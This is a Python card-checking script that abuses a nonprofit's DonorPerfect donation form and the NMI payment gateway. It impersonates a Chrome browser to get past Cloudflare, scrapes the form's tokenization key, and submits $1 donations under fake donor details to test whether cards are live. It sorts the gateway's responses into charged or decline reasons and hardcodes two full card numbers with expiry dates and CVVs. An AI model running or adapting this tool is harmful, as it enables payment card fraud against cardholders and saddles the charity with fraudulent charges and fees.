#!/usr/bin/env python3
# NMI Gateway Checker - Railway Ready
# Uses curl_cffi to bypass Cloudflare

import json
import re
import random
import sys
import os
import time
import uuid
import threading
from datetime import datetime
import urllib3

from curl_cffi import requests as cffi_requests

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ═══════════════════════════════════════════════════════════════════
# CONFIG
# ═══════════════════════════════════════════════════════════════════

CONFIG = {
    'tokenization_key': '98AJnu-5CTm82-47pvVK-ePr2Nt',
    'org_id': 'eb1b9c87-fa91-4b36-b62b-778b6dd25bfb',
    'form_id': 'd80519dd-94d6-4839-a78f-aa6abd08414f',
    'form_name': 'Program Fee Payments',
    'form_version': 1739306579558,
    'org_name': 'BookSpring',
    'form_url': 'https://form-renderer-app.donorperfect.io/give/bookspring/program-fee-payments',
    'last_refresh': 0,
}

UA = 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36'
LOCK = threading.Lock()
REFRESH_INTERVAL = 300

# ═══════════════════════════════════════════════════════════════════
# SESSION (curl_cffi)
# ═══════════════════════════════════════════════════════════════════

def create_session():
    session = cffi_requests.Session(impersonate="chrome124")
    session.headers.update({
        'User-Agent': UA,
        'Accept-Language': 'en-US,en;q=0.9',
    })
    return session

# ═══════════════════════════════════════════════════════════════════
# REFRESH
# ═══════════════════════════════════════════════════════════════════

def full_refresh():
    try:
        session = create_session()
        r = session.get(CONFIG['form_url'], timeout=20, verify=False)
        html = r.text
        org_match = re.search(r'"organizationId"\s*:\s*"([a-f0-9-]+)"', html)
        if org_match: CONFIG['org_id'] = org_match.group(1)
        form_id_match = re.search(r'"formId"\s*:\s*"([a-f0-9-]+)"', html)
        if form_id_match: CONFIG['form_id'] = form_id_match.group(1)
        form_name_match = re.search(r'"formName"\s*:\s*"([^"]+)"', html)
        if form_name_match: CONFIG['form_name'] = form_name_match.group(1)
        form_ver_match = re.search(r'"version"\s*:\s*(\d+)', html)
        if form_ver_match: CONFIG['form_version'] = int(form_ver_match.group(1))
        org_name_match = re.search(r'"organizationName"\s*:\s*"([^"]+)"', html)
        if org_name_match: CONFIG['org_name'] = org_name_match.group(1)
    except:
        pass
    try:
        session = create_session()
        gw = session.get(
            f'https://form-renderer-api.donorperfect.io/api/gateway/organization/{CONFIG["org_id"]}',
            timeout=15, verify=False
        )
        gw_data = gw.json()
        new_key = gw_data.get('value', '') or gw_data.get('tokenizationKey', '')
        if new_key and isinstance(new_key, str):
            CONFIG['tokenization_key'] = new_key
    except:
        pass
    CONFIG['last_refresh'] = time.time()

def ensure_fresh():
    if time.time() - CONFIG['last_refresh'] > REFRESH_INTERVAL:
        with LOCK:
            if time.time() - CONFIG['last_refresh'] > REFRESH_INTERVAL:
                full_refresh()

# ═══════════════════════════════════════════════════════════════════
# CLASSIFY & PARSE
# ═══════════════════════════════════════════════════════════════════

def classify_error(msg):
    msg_lower = str(msg).lower()
    codes = {
        'insufficient': 'INSUFFICIENT_FUNDS', 'cvv': 'CVV_FAILURE', 'cvc': 'CVV_FAILURE',
        'security code': 'CVV_FAILURE', 'expired': 'EXPIRED_CARD', 'invalid card': 'INVALID_CARD',
        'invalid number': 'INVALID_CARD', 'do not honor': 'DO_NOT_HONOR', 'fraud': 'SUSPECTED_FRAUD',
        'stolen': 'LOST_OR_STOLEN', 'lost': 'LOST_OR_STOLEN', 'pickup': 'PICKUP_CARD',
        'limit': 'EXCEED_LIMIT', 'exceed': 'EXCEED_LIMIT', 'not permitted': 'TRANSACTION_NOT_PERMITTED',
        'closed': 'ACCOUNT_BLOCKED', 'blocked': 'ACCOUNT_BLOCKED', 'validation': 'VALIDATION_ERROR',
        'decline': 'DECLINED', 'declined': 'DECLINED',
    }
    for pattern, code in codes.items():
        if pattern in msg_lower:
            return f'Declined | {code} | {msg}'
    return f'Declined | {msg}'

def parse_response(resp):
    status_code = resp.status_code
    text = resp.text
    if status_code == 200:
        try:
            data = resp.json()
            if data.get('success') is True:
                return 'Charged | Donation succeeded'
            elif data.get('failure') is True or data.get('success') is False:
                err_obj = data.get('error', {})
                if isinstance(err_obj, dict):
                    details = err_obj.get('details', {})
                    if isinstance(details, dict):
                        detail_msgs = list(details.values())
                        if detail_msgs:
                            return classify_error(detail_msgs[0])
                    err_msg = err_obj.get('message', '')
                    if err_msg:
                        return classify_error(err_msg)
                    return classify_error(json.dumps(err_obj)[:150])
                return classify_error(str(err_obj)[:150])
            elif 'confirmation' in str(data).lower():
                conf = data.get('confirmationCode', data.get('confirmation', 'N/A'))
                return f'Charged | Confirmation: {conf}'
            else:
                return f'Charged | {json.dumps(data)[:150]}'
        except:
            if 'thank' in text.lower() or 'success' in text.lower():
                return 'Charged | Donation succeeded'
            return f'Response 200 | {text[:150]}'
    elif status_code == 400:
        try:
            data = resp.json()
            errors = data.get('errors', [])
            if isinstance(errors, list) and errors:
                err_msg = errors[0] if isinstance(errors[0], str) else json.dumps(errors[0])
            elif isinstance(data.get('message'), str):
                err_msg = data['message']
            elif isinstance(data.get('title'), str):
                err_msg = data['title']
            else:
                err_msg = json.dumps(data)[:150]
            return classify_error(err_msg)
        except:
            return f'Error 400 | {text[:150]}'
    elif status_code == 422:
        try:
            data = resp.json()
            errors = data.get('errors', data.get('validationErrors', []))
            if isinstance(errors, dict):
                all_errs = []
                for k, v in errors.items():
                    if isinstance(v, list): all_errs.extend(v)
                    else: all_errs.append(str(v))
                err_msg = '; '.join(all_errs) if all_errs else json.dumps(data)[:150]
            elif isinstance(errors, list) and errors:
                err_msg = errors[0] if isinstance(errors[0], str) else json.dumps(errors[0])
            else:
                err_msg = json.dumps(data)[:150]
            return classify_error(err_msg)
        except:
            return f'Validation Error | {text[:150]}'
    else:
        return f'HTTP {status_code} | {text[:150]}'

# ═══════════════════════════════════════════════════════════════════
# PROCESS
# ═══════════════════════════════════════════════════════════════════

def process_nmi_card(ccx):
    try:
        ccx = ccx.strip()
        parts = ccx.split('|')
        if len(parts) < 4:
            return {'status': 'ERROR', 'message': 'INVALID_FORMAT'}
        
        cc = parts[0].strip()
        mm = parts[1].strip().zfill(2)
        yy = parts[2].strip()
        if len(yy) == 2: yy = '20' + yy
        cvv = parts[3].strip()
        ccexp_value = f'{mm}{yy[2:]}'
        
        print(f"\n  Card: {cc[:6]}...{cc[-4:]} | {mm}/{yy}\n")
        
        ensure_fresh()
        tok_key = CONFIG['tokenization_key']
        cart_id = str(uuid.uuid4())
        
        nmi_session = create_session()
        
        print("  [1/8] Creating token...", end=' ')
        create_resp = nmi_session.post(
            'https://secure.nmi.com/token/api/create',
            headers={
                'Accept': 'application/json',
                'Content-Type': 'application/x-www-form-urlencoded',
                'Origin': 'https://secure.nmi.com',
                'Referer': 'https://secure.nmi.com/',
            },
            data=f'tokenizationKey={tok_key}&cartCorrelationId={cart_id}',
            timeout=15, verify=False
        )
        try:
            create_data = create_resp.json()
        except:
            print("❌"); return {'status': 'ERROR', 'message': 'Invalid JSON in token creation'}
        token_id = create_data.get('token', '')
        if not token_id:
            print("❌"); return {'status': 'ERROR', 'message': 'Could not create token'}
        print("✅")
        
        print("  [2/8] Saving card number...", end=' ')
        nmi_session.post(
            'https://secure.nmi.com/token/api/save_multipart_token',
            headers={'Content-Type': 'application/json'},
            json={'tokenizationKey': tok_key, 'cartCorrelationId': cart_id, 'tokenId': token_id,
                  'data': [{'elementId': 'ccnumber', 'value': cc}]},
            timeout=15, verify=False
        )
        print("✅")
        
        print("  [3/8] Saving expiry...", end=' ')
        nmi_session.post(
            'https://secure.nmi.com/token/api/save_multipart_token',
            headers={'Content-Type': 'application/json'},
            json={'tokenizationKey': tok_key, 'cartCorrelationId': cart_id, 'tokenId': token_id,
                  'data': [{'elementId': 'ccexp', 'value': ccexp_value}]},
            timeout=15, verify=False
        )
        print("✅")
        
        print("  [4/8] Saving CVV...", end=' ')
        nmi_session.post(
            'https://secure.nmi.com/token/api/save_multipart_token',
            headers={'Content-Type': 'application/json'},
            json={'tokenizationKey': tok_key, 'cartCorrelationId': cart_id, 'tokenId': token_id,
                  'data': [{'elementId': 'cvv', 'value': cvv}]},
            timeout=15, verify=False
        )
        print("✅")
        
        print("  [5/8] Token lookup...", end=' ')
        lookup_resp = nmi_session.post(
            'https://secure.nmi.com/token/api/lookup',
            headers={'Content-Type': 'application/json'},
            json={'tokenizationKey': tok_key, 'cartCorrelationId': cart_id, 'tokenId': token_id},
            timeout=15, verify=False
        )
        try:
            lookup_data = lookup_resp.json()
        except:
            print("❌"); return {'status': 'ERROR', 'message': 'Invalid JSON in lookup'}
        card_info = lookup_data.get('card', {})
        if not card_info.get('number'):
            print("❌"); return {'status': 'ERROR', 'message': 'Token lookup failed'}
        bin_num = card_info.get('bin', '')
        card_type = card_info.get('type', '').upper()
        card_cat = card_info.get('category', '').upper()
        print(f"✅ ({card_type} {card_cat} BIN:{bin_num})")
        
        email = f'donor{random.randint(100, 999)}@gmail.com'
        now_str = datetime.now().strftime('%Y-%m-%dT%H:%M:%S')
        
        print("  [6/8] Building payload...", end=' ')
        submission_payload = {
            'meta-data': {
                'formId': CONFIG['form_id'],
                'formVersion': CONFIG['form_version'],
                'formName': CONFIG['form_name'],
                'localDateTime': now_str,
                'hiddenFields': [],
                'organizationName': CONFIG['org_name'],
                'organizationId': CONFIG['org_id'],
            },
            'data': {
                'gift_amount': '1', 'gift_type': 'oneTime',
                'first_name': 'John', 'last_name': 'Smith',
                'email': email, 'address': '123 Main St',
                'city': 'New York', 'state': 'NY', 'zip': '10001',
                'country': 'US', 'phone': '', 'employer': '',
                'payment_method': 'credit_card',
            },
            'payment-data': {
                'card': card_info, 'token': token_id,
                'cartCorrelationId': cart_id, 'check': lookup_data.get('check', {}),
            },
            'paypal-data': {},
        }
        print("✅")
        
        print("  [7/8] Submitting donation...", end=' ')
        dp_session = create_session()
        submit_resp = dp_session.post(
            'https://form-renderer-api.donorperfect.io/api/FormSubmission',
            headers={
                'Accept': 'application/json, text/plain, */*',
                'Content-Type': 'application/json',
                'Origin': 'https://form-renderer-app.donorperfect.io',
                'Referer': 'https://form-renderer-app.donorperfect.io/',
            },
            json=submission_payload, timeout=30, verify=False
        )
        print("✅")
        
        print("  [8/8] Processing result...")
        raw_result = parse_response(submit_resp)
        if "Charged" in raw_result:
            return {'status': 'CHARGED', 'message': raw_result}
        elif "Declined" in raw_result:
            return {'status': 'DECLINED', 'message': raw_result}
        else:
            return {'status': 'ERROR', 'message': raw_result}
    
    except Exception as e:
        return {'status': 'ERROR', 'message': f'Exception: {str(e)[:150]}'}

# ═══════════════════════════════════════════════════════════════════
# RAILWAY ENTRY POINT (test cards directly)
# ═══════════════════════════════════════════════════════════════════

if __name__ == '__main__':
    print("  \033[96m\033[1mNMI $1 CHECKER - RAILWAY\033[0m")
    print("  \033[90m───────────────\033[0m\n")
    print("  Merchant: (SafeSave)\n")
    print("  Testing cards:\n")
    
    # تشغيل الـ refresh
    full_refresh()
    
    # الكارتين اللي عايز نختبرهم
    test_cards = [
        "5204165826860599|12|2026|412",
        "4538263903473038|05|2028|710",
    ]
    
    for i, card in enumerate(test_cards, 1):
        print(f"\n{'═' * 50}")
        print(f"[{i}/{len(test_cards)}] {card}")
        print("═" * 50)
        
        result = process_nmi_card(card)
        
        icon = {'CHARGED': '✅', 'DECLINED': '❌', 'ERROR': '⚠️'}.get(result['status'], '❌')
        print(f'\n  {icon} [{result["status"]}]')
        print(f'  📝 {result["message"]}')
        print()
        time.sleep(2)
    
    print("\n✅ Done! Check the results above.")
